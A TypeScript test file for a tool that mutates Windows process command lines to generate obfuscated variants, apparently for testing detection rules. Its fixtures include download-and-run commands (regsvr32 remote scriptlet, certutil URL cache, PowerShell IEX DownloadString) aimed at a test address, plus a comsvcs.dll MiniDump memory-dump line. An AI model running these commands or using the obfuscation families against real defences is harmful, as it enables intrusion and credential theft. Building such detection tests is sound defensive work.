import { describe, expect, it } from "vitest";
import { mutate, generateMutants } from "../src/mutate/index.ts";
import { matchPsSwitch, parsePsCli, psScriptText } from "../src/mutate/pscli.ts";
import type { ProcEvent } from "../src/types.ts";
import { psDecode, psEncode } from "../src/util/encoding.ts";
import { splitArgs } from "../src/util/text.ts";
import { fx } from "./fixtures/events.ts";

const PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
const psEvent = (cmd: string) => fx({ Image: PS, OriginalFileName: "PowerShell.EXE", CommandLine: cmd });
const cmdEvent = (cmd: string) => fx({ Image: "C:\\Windows\\System32\\cmd.exe", OriginalFileName: "Cmd.Exe", CommandLine: cmd });
const SEEDS = Array.from({ length: 25 }, (_, i) => 1000 + i * 7919);

function applied(e: ProcEvent, fam: Parameters<typeof mutate>[1]) {
  return SEEDS.map((s) => mutate(e, fam, s)).filter((m) => m.applicable);
}

/** What cmd.exe does to an unquoted region: drop a caret and keep the escaped character. */
function cmdStripCarets(s: string): string {
  let out = "";
  let inQuote = false;
  for (let i = 0; i < s.length; i++) {
    const c = s[i]!;
    if (c === '"') inQuote = !inQuote;
    if (c === "^" && !inQuote && i + 1 < s.length) {
      out += s[i + 1];
      i++;
      continue;
    }
    out += c;
  }
  return out;
}

describe("mutation families preserve the invariant each one claims", () => {
  it("case: only case changes, and URL values after a switch keep their case", () => {
    const e = fx({ Image: "C:\\Windows\\System32\\regsvr32.exe", OriginalFileName: "REGSVR32.EXE", CommandLine: "C:\\Windows\\System32\\regsvr32.exe /s /u /i:http://198.51.100.7/Payload.sct scrobj.dll" });
    const ms = applied(e, "case");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) {
      expect(m.event.CommandLine.toLowerCase()).toBe(e.CommandLine.toLowerCase());
      expect(m.event.CommandLine).toContain("http://198.51.100.7/Payload.sct");
      expect(m.event.Image.toLowerCase()).toBe(e.Image.toLowerCase());
    }
  });

  it("case: a Base64 payload is never touched", () => {
    const e = psEvent(`powershell.exe -ExecutionPolicy Bypass -enc ${psEncode("Get-Date")}`);
    for (const m of applied(e, "case")) expect(m.event.CommandLine).toContain(psEncode("Get-Date"));
  });

  it("caret: only for cmd.exe, outside quotes, and cmd.exe parsing removes them again", () => {
    const e = cmdEvent('cmd.exe /c whoami /all & echo "a^b"');
    const ms = applied(e, "caret");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) {
      expect(cmdStripCarets(m.event.CommandLine)).toBe(cmdStripCarets(e.CommandLine));
      expect(m.event.CommandLine).toContain('"a^b"');
    }
    expect(applied(psEvent("powershell.exe -c whoami"), "caret")).toHaveLength(0);
    expect(applied(cmdEvent('cmd.exe /c "whoami /all"'), "caret")).toHaveLength(0);
  });

  it("psparam: every respelled switch still resolves to the same powershell.exe parameter", () => {
    const e = psEvent(`powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand ${psEncode("Get-Date")}`);
    const original = parsePsCli(e.CommandLine).groups.map((g) => g.spec?.name);
    const ms = applied(e, "psparam");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) {
      const cli = parsePsCli(m.event.CommandLine);
      expect(cli.groups.map((g) => g.spec?.name)).toEqual(original);
      expect(cli.argv[cli.encodedIdx! + 1]!.value).toBe(psEncode("Get-Date"));
    }
    expect(matchPsSwitch("-e")?.name).toBe("encodedcommand");
    expect(matchPsSwitch("-ex")?.name).toBe("executionpolicy");
    expect(matchPsSwitch("/nop")?.name).toBe("noprofile");
    expect(matchPsSwitch(String.fromCharCode(0x2013) + "noni")?.name).toBe("noninteractive");
    expect(matchPsSwitch("-no")).toBeNull();
  });

  it("whitespace: the argument vector is unchanged", () => {
    const e = fx({ Image: "C:\\Windows\\System32\\schtasks.exe", OriginalFileName: "schtasks.exe", CommandLine: 'schtasks /create /tn "Daily Task" /sc daily /tr "cmd.exe /c calc.exe"' });
    const ms = applied(e, "whitespace");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) expect(splitArgs(m.event.CommandLine).map((a) => a.value)).toEqual(splitArgs(e.CommandLine).map((a) => a.value));
  });

  it("pathalias: Image is unchanged and the alias resolves to it", () => {
    const e = fx({ Image: "C:\\Windows\\System32\\certutil.exe", OriginalFileName: "CertUtil.exe", CommandLine: "certutil.exe -urlcache -f http://198.51.100.7/a a.txt" });
    const ms = applied(e, "pathalias");
    expect(ms.length).toBeGreaterThan(0);
    const resolve = (p: string) => {
      const parts: string[] = [];
      for (const seg of p.replace(/\//g, "\\").split("\\")) {
        if (seg === "..") parts.pop();
        else parts.push(seg);
      }
      let r = parts.join("\\").toLowerCase();
      if (!r.includes("\\")) r = "c:\\windows\\system32\\" + r;
      if (!r.endsWith(".exe")) r += ".exe";
      return r;
    };
    for (const m of ms) {
      expect(m.event.Image).toBe(e.Image);
      expect(resolve(splitArgs(m.event.CommandLine)[0]!.value)).toBe(e.Image.toLowerCase());
      expect(splitArgs(m.event.CommandLine).slice(1).map((a) => a.value)).toEqual(splitArgs(e.CommandLine).slice(1).map((a) => a.value));
    }
  });

  it("rename: OriginalFileName and hashes are kept, the arguments are unchanged", () => {
    const e = fx({ Image: "C:\\Windows\\System32\\rundll32.exe", OriginalFileName: "RUNDLL32.EXE", Hashes: "SHA256=FIXTURE", CommandLine: "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\out.dmp full" });
    const ms = applied(e, "rename");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) {
      expect(m.event.OriginalFileName).toBe("RUNDLL32.EXE");
      expect(m.event.Hashes).toBe("SHA256=FIXTURE");
      expect(m.event.Image).not.toBe(e.Image);
      expect(splitArgs(m.event.CommandLine).slice(1).map((a) => a.value)).toEqual(splitArgs(e.CommandLine).slice(1).map((a) => a.value));
    }
  });

  it("argorder: the same switches with the same values, the script still last", () => {
    const e = psEvent("powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command Get-Date");
    const ms = applied(e, "argorder");
    expect(ms.length).toBeGreaterThan(0);
    const groups = (cmd: string) => {
      const cli = parsePsCli(cmd);
      return cli.groups.map((g) => g.idx.map((i) => cli.argv[i]!.value).join(" ")).sort();
    };
    for (const m of ms) {
      expect(groups(m.event.CommandLine)).toEqual(groups(e.CommandLine));
      expect(psScriptText(parsePsCli(m.event.CommandLine))).toBe("Get-Date");
    }
  });

  it("encode: -Command to -EncodedCommand and back carry the same script", () => {
    const plain = psEvent(`powershell.exe -nop -Command ${JSON.stringify("Write-Host 'hi'; Get-Date")}`);
    for (const m of applied(plain, "encode")) {
      const cli = parsePsCli(m.event.CommandLine);
      expect(psDecode(cli.argv[cli.encodedIdx! + 1]!.value)).toBe("Write-Host 'hi'; Get-Date");
    }
    const script = 'Write-Host "quoted \\ path"; Get-Date';
    const enc = psEvent(`powershell.exe -nop -enc ${psEncode(script)}`);
    const back = applied(enc, "encode");
    expect(back.length).toBeGreaterThan(0);
    for (const m of back) expect(psScriptText(parsePsCli(m.event.CommandLine))).toBe(script);
  });

  it("backtick: removing backticks before ordinary letters gives back the original", () => {
    const e = psEvent("powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/x'); Invoke-Expression 'literal'\"");
    const ms = applied(e, "backtick");
    expect(ms.length).toBeGreaterThan(0);
    for (const m of ms) {
      expect(m.event.CommandLine.replace(/`(?![0abefnrtuvABEFNRTUV])/g, "")).toBe(e.CommandLine);
      expect(m.event.CommandLine).toContain("'literal'");
      expect(m.event.CommandLine).toContain("'http://198.51.100.7/x'");
    }
  });

  it("mutation is deterministic in (event, family, seed) and records its edit", () => {
    const e = psEvent("powershell.exe -NoProfile -Command Get-Date");
    const a = mutate(e, "psparam", 42);
    const b = mutate(e, "psparam", 42);
    expect(a).toEqual(b);
    expect(a.event._mutation).toEqual({ parentId: e.id, family: "psparam", seed: 42 });
    expect(a.edits[0]?.field).toBe("CommandLine");
    expect(a.reason.length).toBeGreaterThan(20);
  });

  it("generateMutants removes duplicates of an excluded set (training variants)", () => {
    const e = psEvent("powershell.exe -NoProfile -Command Get-Date");
    const first = generateMutants([e], ["psparam"], SEEDS, 6);
    const sigs = new Set(first.mutants.map((m) => [m.event.Image, m.event.CommandLine, m.event.OriginalFileName ?? "", m.event.ParentImage ?? "", m.event.ParentCommandLine ?? ""].join("\u0001")));
    const second = generateMutants([e], ["psparam"], SEEDS.map((s) => s + 1), 6, sigs);
    for (const m of second.mutants) expect(first.mutants.some((x) => x.event.CommandLine === m.event.CommandLine)).toBe(false);
  });
});
